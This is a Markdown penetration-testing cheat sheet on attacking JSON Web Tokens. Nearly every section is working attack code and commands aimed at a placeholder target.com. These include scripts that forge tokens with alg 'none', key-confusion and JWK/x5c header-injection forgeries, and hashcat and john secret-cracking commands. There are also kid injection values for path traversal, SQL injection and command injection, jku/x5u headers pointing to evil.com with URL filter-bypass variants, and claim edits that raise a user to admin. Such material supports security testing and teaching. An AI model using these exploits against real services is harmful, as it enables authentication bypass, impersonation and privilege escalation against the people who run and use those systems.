# JWT Attacks

> JSON Web Tokens (JWTs) are widely used for stateless authentication and authorization in modern web applications and APIs. When improperly implemented, JWTs can be forged, manipulated, or exploited to bypass authentication, escalate privileges, and impersonate other users. JWT vulnerabilities stem from weak signing algorithms, insufficient verification, leaked secrets, and flawed claim validation.

## Summary

* [Tools](#tools)
* [JWT Structure](#jwt-structure)
* [Algorithm Confusion Attacks](#algorithm-confusion-attacks)
    * [None Algorithm](#none-algorithm)
    * [RS256 to HS256 Key Confusion](#rs256-to-hs256-key-confusion)
* [Secret Brute-Forcing](#secret-brute-forcing)
* [Header Parameter Injection](#header-parameter-injection)
    * [kid (Key ID) Injection](#kid-key-id-injection)
    * [jku (JWK Set URL) Injection](#jku-jwk-set-url-injection)
    * [x5u (X.509 URL) Injection](#x5u-x509-url-injection)
    * [x5c (X.509 Certificate Chain) Injection](#x5c-x509-certificate-chain-injection)
* [JWK Header Injection](#jwk-header-injection)
* [Claim Manipulation](#claim-manipulation)
    * [Subject (sub) Claim](#subject-sub-claim)
    * [Role/Admin Claims](#roleadmin-claims)
    * [Issuer (iss) Claim](#issuer-iss-claim)
    * [Audience (aud) Claim](#audience-aud-claim)
    * [Expiration Bypass](#expiration-bypass)
* [JWT Replay Attacks](#jwt-replay-attacks)
* [Cross-Service JWT Relay](#cross-service-jwt-relay)
* [jwks.json Exploitation](#jwksjson-exploitation)
* [Unverified Signature](#unverified-signature)
* [Labs](#labs)
* [References](#references)


## Tools

* [ticarpi/jwt_tool](https://github.com/ticarpi/jwt_tool) — Toolkit for testing, tweaking, and cracking JWTs
* [brendan-rius/c-jwt-cracker](https://github.com/brendan-rius/c-jwt-cracker) — Brute-force HS256 JWT secrets in C
* [lmammino/jwt-cracker](https://github.com/lmammino/jwt-cracker) — HS256 JWT secret brute-forcer (Node.js)
* [hashcat](https://hashcat.net/hashcat/) — Mode 16500 for JWT cracking with GPU acceleration
* [john](https://github.com/openwall/john) — John the Ripper with JWT support
* [jwt.io](https://jwt.io/) — Online JWT debugger and decoder
* [portswigger/JWT Editor](https://portswigger.net/bappstore/26aaa5ded2f74beea19e2ed8345a93dd) — Burp Suite extension for JWT manipulation
* [silentsignal/rsa_sign2n](https://github.com/silentsignal/rsa_sign2n) — Recover RSA public keys from JWT signatures


## JWT Structure

A JWT consists of three Base64URL-encoded parts separated by dots:

```
Header.Payload.Signature

eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c
```

**Header** — specifies algorithm and token type:

```json
{
  "alg": "HS256",
  "typ": "JWT"
}
```

**Payload** — contains claims (user data, permissions, metadata):

```json
{
  "sub": "1234567890",
  "name": "John Doe",
  "role": "user",
  "iat": 1516239022,
  "exp": 1516242622
}
```

**Signature** — HMAC or RSA/ECDSA signature over `base64url(header).base64url(payload)`.

```bash
# Decode a JWT quickly
echo "eyJhbGciOiJIUzI1NiJ9" | base64 -d 2>/dev/null
python3 -c "import jwt; print(jwt.decode('TOKEN', options={'verify_signature': False}))"
jwt_tool TOKEN
```


## Algorithm Confusion Attacks

### None Algorithm

If the server accepts tokens with `"alg": "none"`, the signature is not verified.

```python
import base64, json

header = base64.urlsafe_b64encode(json.dumps({"alg": "none", "typ": "JWT"}).encode()).rstrip(b'=')
payload = base64.urlsafe_b64encode(json.dumps({"sub": "admin", "role": "admin", "iat": 1700000000}).encode()).rstrip(b'=')
token = header.decode() + "." + payload.decode() + "."
print(token)
```

**Variations that bypass naive algorithm checks:**

```
"alg": "none"
"alg": "None"
"alg": "NONE"
"alg": "nOnE"
"alg": "noNe"
```

```bash
# jwt_tool automated none attack
python3 jwt_tool.py TOKEN -X a

# Manual with curl
curl -H "Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9." \
     https://target.com/api/admin
```

### RS256 to HS256 Key Confusion

If the server uses RS256 (asymmetric) but also accepts HS256 (symmetric), the attacker can sign with the **public key** (which is often publicly available) as the HMAC secret.

```bash
# 1. Obtain the server's public key
curl -s https://target.com/.well-known/jwks.json
curl -s https://target.com/api/keys
openssl s_client -connect target.com:443 | openssl x509 -pubkey -noout

# 2. Convert JWK to PEM if needed
python3 -c "
from jwt.algorithms import RSAAlgorithm
import json
jwk = json.loads(open('jwks.json').read())['keys'][0]
print(RSAAlgorithm.from_jwk(json.dumps(jwk)).public_bytes(
    encoding=serialization.Encoding.PEM,
    format=serialization.PublicFormat.SubjectPublicKeyInfo
).decode())
"

# 3. Sign a forged token with the public key as HS256 secret
python3 jwt_tool.py TOKEN -X k -pk public.pem

# Manual approach
python3 -c "
import jwt
public_key = open('public.pem').read()
token = jwt.encode({'sub': 'admin', 'role': 'admin'}, public_key, algorithm='HS256')
print(token)
"
```


## Secret Brute-Forcing

Weak HS256 secrets can be cracked offline since the attacker has the token (and thus the hash).

```bash
# hashcat (GPU-accelerated, fastest)
hashcat -a 0 -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt
hashcat -a 3 -m 16500 jwt.txt ?a?a?a?a?a?a  # Mask attack for short secrets

# john the ripper
john jwt.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=HMAC-SHA256

# jwt_tool dictionary attack
python3 jwt_tool.py TOKEN -C -d /usr/share/wordlists/rockyou.txt

# jwt-cracker (Node.js — fast for short secrets)
jwt-cracker -t TOKEN -a abcdefghijklmnopqrstuvwxyz0123456789 -l 6

# c-jwt-cracker (C — fastest for very short secrets)
./jwtcrack TOKEN

# Common weak secrets to test immediately
secret
password
key
123456
changeme
your-256-bit-secret
supersecretkey
jwt_secret
my_secret_key
```


## Header Parameter Injection

### kid (Key ID) Injection

The `kid` header tells the server which key to use for verification. If it's used in a file path or database query, it can be injected.

```json
// Directory traversal — point to a known file
{
  "alg": "HS256",
  "typ": "JWT",
  "kid": "../../../dev/null"
}
// Sign with an empty string as the secret (contents of /dev/null)

{
  "kid": "../../etc/hostname"
}
// Sign with the server's hostname as the secret
```

```bash
# jwt_tool kid injection
python3 jwt_tool.py TOKEN -I -hc kid -hv "../../dev/null" -S hs256 -p ""
python3 jwt_tool.py TOKEN -I -hc kid -hv "path/traversal/../../to/known/file" -S hs256 -p "known_file_content"
```

```json
// SQL injection via kid
{
  "kid": "' UNION SELECT 'known_secret' -- ",
  "alg": "HS256"
}
// The server queries: SELECT key FROM keys WHERE id = '' UNION SELECT 'known_secret' --'
// Sign with 'known_secret'

// Command injection via kid
{
  "kid": "| /usr/bin/env echo -n 'secret'",
  "alg": "HS256"
}
```

### jku (JWK Set URL) Injection

The `jku` header specifies a URL to fetch the JSON Web Key Set for verification.

```bash
# 1. Generate an RSA key pair
openssl genrsa -out attacker.pem 2048
openssl rsa -in attacker.pem -pubout -out attacker_pub.pem

# 2. Create a JWKS file and host it
python3 -c "
from authlib.jose import JsonWebKey
import json
key = JsonWebKey.import_key(open('attacker.pem').read(), {'kty': 'RSA'})
jwks = {'keys': [key.as_dict()]}
print(json.dumps(jwks, indent=2))
" > jwks.json
# Host at https://evil.com/.well-known/jwks.json

# 3. Create a JWT with jku pointing to attacker server
python3 jwt_tool.py TOKEN -X s -ju "https://evil.com/.well-known/jwks.json"
```

```json
{
  "alg": "RS256",
  "typ": "JWT",
  "jku": "https://evil.com/.well-known/jwks.json"
}
```

**URL bypass variants when server filters jku:**

```
jku: https://target.com@evil.com/jwks.json
jku: https://target.com#@evil.com/jwks.json
jku: https://evil.com/target.com/jwks.json
jku: https://target.com.evil.com/jwks.json
jku: https://evil.com%23.target.com/jwks.json
jku: https://target.com/.well-known/../../../evil/jwks.json
```

### x5u (X.509 URL) Injection

Similar to `jku`, but points to an X.509 certificate chain.

```bash
# 1. Generate a self-signed certificate
openssl req -x509 -nodes -newkey rsa:2048 -keyout attacker.key -out attacker.crt -subj "/CN=evil.com"

# 2. Host the certificate chain
# 3. Set x5u in the JWT header
{
  "alg": "RS256",
  "x5u": "https://evil.com/attacker.crt"
}

# 4. Sign the JWT with attacker.key
```

### x5c (X.509 Certificate Chain) Injection

Embed the attacker's certificate directly in the JWT header.

```python
import jwt, json, base64
from cryptography import x509
from cryptography.hazmat.primitives import serialization

cert_pem = open("attacker.crt").read()
cert = x509.load_pem_x509_certificate(cert_pem.encode())
cert_der = cert.public_bytes(serialization.Encoding.DER)
x5c_value = base64.b64encode(cert_der).decode()

key = open("attacker.key").read()
headers = {"alg": "RS256", "x5c": [x5c_value]}
token = jwt.encode({"sub": "admin", "role": "admin"}, key, algorithm="RS256", headers=headers)
print(token)
```


## JWK Header Injection

Embed the signing key directly in the JWT header so the server uses the attacker's key for verification.

```bash
# jwt_tool JWK injection
python3 jwt_tool.py TOKEN -X i

# Manual: embed a JWK in the header
python3 -c "
import jwt, json
from jwt.algorithms import RSAAlgorithm
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.primitives import serialization

private_key = rsa.generate_private_key(65537, 2048)
public_key = private_key.public_key()
jwk = json.loads(RSAAlgorithm.to_jwk(public_key))

headers = {'alg': 'RS256', 'jwk': jwk}
payload = {'sub': 'admin', 'role': 'admin'}
pem = private_key.private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.PKCS8, serialization.NoEncryption())
token = jwt.encode(payload, pem, algorithm='RS256', headers=headers)
print(token)
"
```


## Claim Manipulation

### Subject (sub) Claim

```bash
# Change user identity
python3 jwt_tool.py TOKEN -I -pc sub -pv "admin"
python3 jwt_tool.py TOKEN -I -pc sub -pv "1"      # user ID 1 is often admin
python3 jwt_tool.py TOKEN -I -pc user_id -pv "1"
```

### Role/Admin Claims

```bash
# Escalate privileges
python3 jwt_tool.py TOKEN -I -pc role -pv "admin"
python3 jwt_tool.py TOKEN -I -pc admin -pv "true"
python3 jwt_tool.py TOKEN -I -pc is_admin -pv "1"
python3 jwt_tool.py TOKEN -I -pc access_level -pv "9"
python3 jwt_tool.py TOKEN -I -pc groups -pv '["admin","superuser"]'

# Common claim names for privilege escalation
role, roles, admin, is_admin, isAdmin, superuser, permissions,
access_level, user_type, account_type, privilege, group, groups,
scope, scopes, authorities, realm_access
```

### Issuer (iss) Claim

```bash
# Cross-tenant attack — change issuer to access another tenant
python3 jwt_tool.py TOKEN -I -pc iss -pv "https://accounts.other-tenant.com"

# Issuer confusion in multi-service architectures
python3 jwt_tool.py TOKEN -I -pc iss -pv "internal-service"
```

### Audience (aud) Claim

```bash
# Access a different service with the same token
python3 jwt_tool.py TOKEN -I -pc aud -pv "admin-api"
python3 jwt_tool.py TOKEN -I -pc aud -pv "internal"
```

### Expiration Bypass

```bash
# Set expiration far in the future
python3 jwt_tool.py TOKEN -I -pc exp -pv "9999999999"

# Remove expiration claim entirely
python3 jwt_tool.py TOKEN -I -dc exp

# Set "not before" to the past
python3 jwt_tool.py TOKEN -I -pc nbf -pv "0"
```


## JWT Replay Attacks

```
1. Capture a valid JWT (via MITM, XSS, logs, Referer leakage)
2. Replay the JWT from a different session/IP

# Check if the server validates:
- IP binding (X-Forwarded-For may bypass)
- User-Agent binding
- jti (JWT ID) for single-use tokens
- Token revocation / blacklist

# If no jti or revocation mechanism:
curl -H "Authorization: Bearer CAPTURED_TOKEN" https://target.com/api/sensitive
# Token works from any context until expiration
```


## Cross-Service JWT Relay

```
# Microservice A issues JWT for its API
# Microservice B accepts the same JWT without checking iss/aud

1. Obtain a valid JWT from Service A (low-privilege)
2. Send it to Service B (high-privilege internal API)
3. If Service B doesn't validate issuer/audience, the token works

# Common in:
- Kubernetes services sharing the same JWT signing key
- Microservices trusting the same identity provider
- Multi-tenant applications with shared signing infrastructure
```


## jwks.json Exploitation

```bash
# Discover the JWKS endpoint
curl https://target.com/.well-known/jwks.json
curl https://target.com/oauth/jwks
curl https://target.com/api/keys
curl https://target.com/.well-known/openid-configuration | jq .jwks_uri

# Extract the public key
python3 -c "
import requests, json
from jwt.algorithms import RSAAlgorithm
jwks = requests.get('https://target.com/.well-known/jwks.json').json()
for key in jwks['keys']:
    pub = RSAAlgorithm.from_jwk(json.dumps(key))
    print(pub.public_bytes(
        encoding=serialization.Encoding.PEM,
        format=serialization.PublicFormat.SubjectPublicKeyInfo
    ).decode())
"

# Recover public key from two signed tokens (rsa_sign2n)
python3 jwt_forgery.py token1 token2
```


## Unverified Signature

Some applications decode the JWT payload without verifying the signature at all.

```bash
# Test: modify the payload but keep the original signature
# If the server accepts it, signatures are not verified

# 1. Decode the original token
python3 jwt_tool.py TOKEN

# 2. Modify the payload (change sub to admin)
# 3. Re-encode WITHOUT re-signing
# 4. Send to the server

python3 -c "
import base64, json
parts = 'ORIGINAL.TOKEN.HERE'.split('.')
payload = json.loads(base64.urlsafe_b64decode(parts[1] + '=='))
payload['sub'] = 'admin'
payload['role'] = 'admin'
new_payload = base64.urlsafe_b64encode(json.dumps(payload).encode()).rstrip(b'=').decode()
print(parts[0] + '.' + new_payload + '.' + parts[2])
"
```


## Labs

* [PortSwigger — JWT Authentication Bypass via Unverified Signature](https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-unverified-signature)
* [PortSwigger — JWT Authentication Bypass via Flawed Signature Verification](https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-flawed-signature-verification)
* [PortSwigger — JWT Authentication Bypass via Weak Signing Key](https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-weak-signing-key)
* [PortSwigger — JWT Authentication Bypass via jwk Header Injection](https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-jwk-header-injection)
* [PortSwigger — JWT Authentication Bypass via jku Header Injection](https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-jku-header-injection)
* [PortSwigger — JWT Authentication Bypass via kid Header Path Traversal](https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-kid-header-path-traversal)
* [PortSwigger — JWT Authentication Bypass via Algorithm Confusion](https://portswigger.net/web-security/jwt/algorithm-confusion/lab-jwt-authentication-bypass-via-algorithm-confusion)
* [Auth0 CTF Challenges](https://auth0.com/)
* [HackTheBox JWT Challenges](https://www.hackthebox.com/)


## References

* [PortSwigger — JWT Attacks](https://portswigger.net/web-security/jwt)
* [OWASP — JSON Web Token Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html)
* [RFC 7519 — JSON Web Token](https://datatracker.ietf.org/doc/html/rfc7519)
* [RFC 7515 — JSON Web Signature](https://datatracker.ietf.org/doc/html/rfc7515)
* [HackTricks — JWT Vulnerabilities](https://book.hacktricks.xyz/pentesting-web/hacking-jwt-json-web-tokens)
* [PayloadsAllTheThings — JSON Web Token](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/JSON%20Web%20Token)
* [Auth0 — JWT Handbook](https://auth0.com/resources/ebooks/jwt-handbook)
* [ticarpi — Attacking JWTs](https://ticarpi.com/attacking-jwt/)
